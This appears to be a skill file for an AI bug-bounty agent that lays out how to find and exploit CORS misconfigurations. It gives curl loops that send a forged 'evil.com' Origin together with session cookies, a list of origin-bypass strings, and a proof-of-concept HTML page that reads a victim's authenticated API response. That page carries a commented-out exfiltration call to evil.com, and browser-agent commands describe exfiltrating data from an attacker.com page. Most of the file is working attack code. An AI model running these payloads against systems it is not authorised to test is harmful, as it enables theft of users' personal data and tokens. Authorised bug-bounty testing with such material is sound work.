---
name: hunt-cors
description: Hunt CORS Misconfiguration — wildcard with credentials, null origin, regex with subdomain trust, pre-flight bypass, postMessage origin checks. High when it leads to credentialed data theft. Use when testing API endpoints, SPAs, or any app with Access-Control headers.
sources: hackerone_public, github
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


# HUNT-CORS — Cross-Origin Resource Sharing Misconfiguration

## Crown Jewel Targets

CORS bugs pay High when they allow an attacker-controlled origin to read sensitive authenticated responses.

**Highest-value chains:**
- **Reflect-any-origin with credentials** — server echoes Origin header + `Access-Control-Allow-Credentials: true` → any site reads authed API responses
- **Null origin trust** — `Access-Control-Allow-Origin: null` trusted, sandbox iframe sends null-origin requests
- **Subdomain regex bypass** — trusted regex `^https?://.*\.target\.com$` → `attacker.target.com.evil.com` bypasses
- **Subdomain takeover + CORS** — dangling subdomain → takeover → use as trusted origin
- **postMessage missing origin check** — `window.addEventListener('message',...)` without checking `event.origin`

---

## Attack Surface Signals

```
Any endpoint returning Access-Control-Allow-Origin header
API endpoints: /api/*, /v1/*, /graphql
Profile/account: /api/me, /api/profile, /api/user
Financial: /api/balance, /api/transactions
Admin: /api/admin/*, /api/internal/*
```

---

## Step-by-Step Hunting Methodology

### Phase 1 — Discover CORS Endpoints
```bash
# Probe all API endpoints for CORS headers
cat $RECON_BASE/$TARGET/api-endpoints.txt | while read url; do
  result=$(curl -s -I "$url" \
    -H "Origin: https://evil.com" \
    -H "Cookie: $SESSION_COOKIE" | \
    grep -i "access-control")
  [ -n "$result" ] && echo "$url: $result"
done

# httpx bulk check
cat $RECON_BASE/$TARGET/live-hosts.txt | awk '{print $1}' | \
  httpx -H "Origin: https://evil.com" -match-string "access-control-allow-origin"
```

### Phase 2 — Test Reflect-Any-Origin
```bash
# Does server reflect the Origin header?
curl -s -I https://$TARGET/api/me \
  -H "Origin: https://evil.com" \
  -H "Cookie: $SESSION_COOKIE" | grep -i "access-control"

# Vulnerable response:
# Access-Control-Allow-Origin: https://evil.com   ← reflects back
# Access-Control-Allow-Credentials: true           ← credentials allowed

# Test null origin
curl -s -I https://$TARGET/api/me \
  -H "Origin: null" \
  -H "Cookie: $SESSION_COOKIE" | grep -i "access-control"
```

### Phase 3 — Test Subdomain Regex Bypass
```bash
# If *.target.com is trusted, try bypasses
for ORIGIN in \
  "https://evil.target.com" \
  "https://target.com.evil.com" \
  "https://nottarget.com" \
  "https://EVIL.target.com" \
  "https://evil%60target.com" \
  "http://target.com" \
  "https://attackertarget.com" \
  "https://sub.attackertarget.com" \
  "https://sub.attacker target.com" \
  "https://sub.attacker%target.com" \
  "https://attacker.com/target.com"; do
  RESULT=$(curl -s -I https://$TARGET/api/me \
    -H "Origin: $ORIGIN" \
    -H "Cookie: $SESSION_COOKIE" | grep -i "access-control-allow-origin")
  echo "$ORIGIN → $RESULT"
done
```

### Phase 3b — Same Origin, Different Method
After finding a CORS misconfig with GET, test if the same origin header is reflected when using POST/PUT/DELETE — some servers validate origin per-method.

### Phase 4 — PoC HTML
```html
<!-- Host on evil.com, open in browser while logged into target -->
<html><body>
<div id="out"></div>
<script>
fetch("https://TARGET/api/me", {credentials: "include"})
  .then(r => r.json())
  .then(d => {
    document.getElementById("out").innerText = JSON.stringify(d);
    // Exfil: fetch("https://evil.com/log?d=" + encodeURIComponent(JSON.stringify(d)));
  });
</script>
</body></html>
```

### Phase 5 — postMessage Check
```bash
# Grep JS files for postMessage handlers without origin check
grep -r "addEventListener.*message" $RECON_BASE/$TARGET/ --include="*.js" | \
  grep -v "event.origin"
# Look for handlers that process data without origin validation
```

---

## Automation
```bash
# corsy
pip3 install corsy
corsy -u https://$TARGET -t 10 --headers "Cookie: $SESSION_COOKIE"

# CORScanner (comprehensive origin probing)
pip3 install corscanner
corscanner -i $RECON_BASE/$TARGET/api-endpoints.txt

# CorsMe (multi-threaded)
corsme -i $RECON_BASE/$TARGET/live-hosts.txt -o cors-vulns.txt

# theftfuzzer — test for preflight bypass
python3 theftfuzzer.py -u https://$TARGET/api/me -o origins.txt

# meg + gf cors bulk workflow:
# echo "/" > paths && meg -v && gf cors

# Manual bulk scan
while read url; do
  result=$(curl -sI "$url" -H "Origin: https://evil.com" \
    | grep -i "access-control-allow-origin")
  [ -n "$result" ] && echo "$url: $result"
done < $RECON_BASE/$TARGET/api-endpoints.txt
```

---

## Chain Table

| CORS finding | Chain to | Impact |
|-------------|----------|--------|
| Reflects any origin + credentials | Read /api/me, /api/tokens | PII theft, token exfil |
| Trusted subdomain with XSS | XSS → CORS read authed endpoints | Critical combined impact |
| Subdomain takeover available | Register subdomain → use as trusted origin | Full credentialed read |
| postMessage no origin check | Inject malicious iframe | Arbitrary message injection |

---

## Validate with headed browser

Before confirming exploitability, use the browser to validate in a real browser context. The AI Agent navigates a real Chromium instance to test client-side behavior that curl/Burp cannot simulate:

```bash
# Validate CORS misconfig from browser context
openswarm-browser "Open an attacker-controlled page at https://attacker.com that fetches https://target.com/api/me with credentials:include and verify the response is readable"

# Check if cross-origin read works from attacker-controlled origin
openswarm-browser "Serve PoC HTML from attacker domain that uses fetch() to https://target.com/api/profile and confirm the authenticated response is exfiltrated"

# Direct extraction (no API key needed)
openswarm-browser extract <url> "<js_expression>"
```

Use direct `navigate`/`extract` commands when no AI agent is needed. Use the AI Agent (requires API key) for autonomous multi-step validation.

## Validation

- ✅ Confirmed: `Access-Control-Allow-Origin` echoes attacker origin AND `Access-Control-Allow-Credentials: true`
- ✅ PoC: JavaScript on attacker domain reads authenticated API response with victim's data

**Severity:**
- Reflects any origin + credentials + sensitive data: High
- Reflects any origin, no credentials: Low
- Null origin + sensitive endpoint: Medium
- Subdomain takeover chain: High/Critical
- CVSS 3.1: High (7.5 AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N) — reflected origin with credentials
- CVSS 3.1: Medium (4.3 AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N) — null origin
- CVSS 3.1: Low (2.4 AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N) — reflected origin, no credentials

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


